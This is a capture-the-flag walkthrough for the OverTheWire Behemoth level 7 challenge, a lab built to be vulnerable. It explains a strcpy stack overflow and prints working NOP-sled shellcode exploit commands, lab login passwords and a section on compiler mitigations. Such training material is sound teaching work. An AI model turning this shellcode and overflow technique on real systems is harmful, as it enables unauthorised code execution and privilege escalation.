---
title: "OverTheWire Behemoth — Level 7 → 8"
description: "A step by step tutorial for OverTheWire Behemoth Level 7 → 8."
pubDate: "2024-10-15"
slug: "overTheWire-Behemoth-Level-7-to-8"
category: "Pwn"
series: "behemoth"
seriesOrder: 8
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth8.html"
comments: true
readingTime: 4
---

## Login

Log in as **behemoth7** using the password you obtained from Level 6 → 7.

```bash
ssh behemoth7@behemoth.labs.overthewire.org -p 2221
# password: baquxouafo
```

---

## Task

The binary **`/behemoth/behemoth7`** zeroes out all environment variables, so the usual “ret2env shellcode” trick won’t work anymore. Instead, we must inject our **own shellcode directly as program input**, use a **NOP sled**, and overwrite EIP with a guessed return address that lands in the sled.

---

## A little bit of Theory

Earlier Behemoth stages let you stash a large NOP sled and payload inside an environment variable (`$SHELLCODE`) so stack addresses stayed wide and forgiving. `behemoth7` closes that shortcut by walking `envp` at startup and wiping environment strings with `memset()`—and yet it still copies `argv[1]` into a fixed 512-byte stack buffer with an unbounded `strcpy()`.

```text
  Low addresses (top of stack)                                High addresses
  ┌────────────────────────────────┬───────────┬───────────┬──────────────┬───────────┐
  │  char buf[512] + alignment     │ saved EBP │ saved EIP │ NOP sled     │ payload   │
  │  (524 bytes of 'A' padding)    │  (4 B)    │  (4 B)    │ (200 × 0x90) │ (/bin/sh) │
  └────────────────────────────────┴───────────┴───────────┴──────────────┴───────────┘
  |<--------------- 528 bytes ---------------->|  points ─┘
                                                  into sled (e.g. 0xffffd7e0)
```

* **Why placing the sled *after* `saved EIP` works:** Because `strcpy()` keeps copying bytes from `argv[1]` until it hits a `0x00` terminator—regardless of `buf`'s declared size—anything placed immediately after our 4-byte overwritten return address gets written cleanly into the caller's stack frame above `saved EIP`. When `main()` returns, `ret` pops our chosen address into `EIP` and leaves `ESP` pointing right at the start of the 200-byte `\x90` sled.
* **Why 528 bytes instead of 516:** Even when C declares `char buf[512]`, GCC inserts stack alignment padding and local bookkeeping slots between `buf` and `saved EBP` (here adding 12 bytes before the 4-byte `saved EBP` = `528` bytes to `saved EIP`). Always verify empirically in `gdb` (`EIP=0x42424242`) rather than guessing from source alone.
* **Why stack addresses drift between `gdb` and the real shell:** `gdb` injects extra environment variables (`LINES`, `COLUMNS`) and changes `argv[0]` path length (`./behemoth7` vs `/behemoth/behemoth7`). Because this binary wipes `envp` *after* the kernel has already laid out the initial stack, the initial `envp` size still shifts `ESP` by a few dozen bytes—which is exactly why a 200-byte `\x90` sled absorbs small address drift effortlessly.
* **Little-endian packing & `argv` constraints:** x86 stores 32-bit integers least-significant byte first (`0xffffd7e0` → `\xe0\xd7\xff\xff`), and because `argv[1]` is a C string passed to `execve()` and `strcpy()`, neither the return address nor the payload may contain a `0x00` null byte.
* **Companion inspection:** Run `checksec --file=/behemoth/behemoth7` or `readelf -l /behemoth/behemoth7 | grep GNU_STACK` to confirm `RWE` executable stack and absence of stack canary (`__stack_chk_fail` missing in `nm` / `objdump -d`).

**Further reading:**

* [Buffer overflow basics (Wikipedia)](https://en.wikipedia.org/wiki/Stack_buffer_overflow)
* [NOP sleds (Exploit-db)](https://www.exploit-db.com/docs/english/13082-nops---a-beginners-guide.pdf)

---

## Solution

1. **Baseline test**

   ```bash
   ./behemoth7
   # no output, just returns
   ```

   With argument:

   ```bash
   ./behemoth7 AAAA
   # still no output
   ```

   → Suspicious. Let’s `ltrace` it.

2. **Trace with arguments**

   ```bash
   ltrace ./behemoth7 AAAA
   ```

   You’ll see `strcpy` calls → vulnerable.

   All environment vars are cleared (`memset`), so we can’t use `$SHELLCODE`. We must inject shellcode directly.

3. **Overflow test**

   ```bash
   gdb -q ./behemoth7
   (gdb) run $(python -c "print 600 * 'A'")
   ```

   → Segfault at `0x41414141` ✅ we control EIP.

4. **Find exact offset**

   ```bash
   (gdb) run $(python -c "print 528 * 'A' + 'BBBB'")
   ```

   → EIP = `0x42424242` → offset confirmed: **528 bytes**.

5. **Build payload with NOP sled + shellcode**

   ```bash
   python -c 'print "A"*528 + "BBBB" + "\x90"*200 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68" + "\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"'
   ```

   (classic `/bin/sh` shellcode)

6. **Find a return address inside sled**

   After running payload inside gdb, dump stack:

   ```bash
   x/500wx $esp
   ```

   You’ll see sled at e.g. `0xffffd7e0`.

7. **Exploit**

   Use `0xffffd7e0` as RET:

   ```bash
   ./behemoth7 $(python -c "print 528 * 'A' + '\xe0\xd7\xff\xff' + '\x90'*200 + '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80'")
   ```

   → Shell popped.

8. **Grab password**

   ```bash
   whoami
   # behemoth8
   cat /etc/behemoth_pass/behemoth8
   ```

   Result:

   ```
   pheewij7Ae
   ```

---

## Password

```
pheewij7Ae
```

---

## Troubleshooting

* **Segfault but no shell** → your RET missed the sled. Re-run gdb, pick an address inside the `\x90` block.
* **Wrong offset** → ensure EIP becomes `0x42424242` with test payload.
* **Non-alphanum restriction** → some binaries block non-ASCII chars. Here it accepts raw bytes, so classic shellcode works.
* **Environment cleared** → don’t waste time with `$SHELLCODE`. Direct input only.
* **Python 3 encoding note** → on systems where `python` points to Python 3, `print("\xe0...")` emits UTF-8 multi-byte sequences (`0xc3 0xa0...`) instead of raw bytes. Use `python3 -c 'import sys; sys.stdout.buffer.write(b"A"*528 + b"\xe0\xd7\xff\xff" + ...)'` to guarantee raw byte emission.
* **Matching `argv[0]` length** → run `./behemoth7` the exact same way inside `gdb` and outside (or wrap both with `env -i /behemoth/behemoth7 ...`) so stack frame offsets stay almost identical.

---

## How Modern Compilers Kill This Bug Class

Wiping `envp` is a superficial band-aid—it never fixed the underlying unbounded copy (`strcpy`). On any modern Linux build compiled with default GCC/Clang flags, **four independent layers** stop this attack cold:

1. **Bounded string APIs & `_FORTIFY_SOURCE=2/3`:** Replacing `strcpy()` with `strlcpy()` / `snprintf()` (or explicit length checks) prevents out-of-bounds writes, and GCC's fortify checks trap overflows against fixed-size stack buffers at compile/runtime.
2. **Stack Canaries (`-fstack-protector-strong`):** The compiler places a random per-process guard word between `buf` and `saved EBP` and calls `__stack_chk_fail()` before `ret` if the guard is altered.
3. **Non-Executable Stack (`NX` / `-z noexecstack`):** Even if `EIP` is redirected onto the stack, executing a `\x90` sled on an `RW` page triggers an immediate hardware page fault (`SIGSEGV`).
4. **Full ASLR + PIE (`-fPIE -pie`):** Randomizing stack, heap, libc, and executable base addresses invalidates static return addresses like `0xffffd7e0`.

---

## Copy-paste quick run (one shot)

```bash
ssh behemoth7@behemoth.labs.overthewire.org -p 2221
# password: baquxouafo

cd /behemoth

# Exploit with offset, RET and sled
./behemoth7 $(python -c "print 528 * 'A' + '\xe0\xd7\xff\xff' + '\x90'*200 + '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80'")

whoami
cat /etc/behemoth_pass/behemoth8
```

---

**Congrats 🎉** You bypassed the env wipe, injected shellcode directly with a NOP sled, and escalated to **behemoth8**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

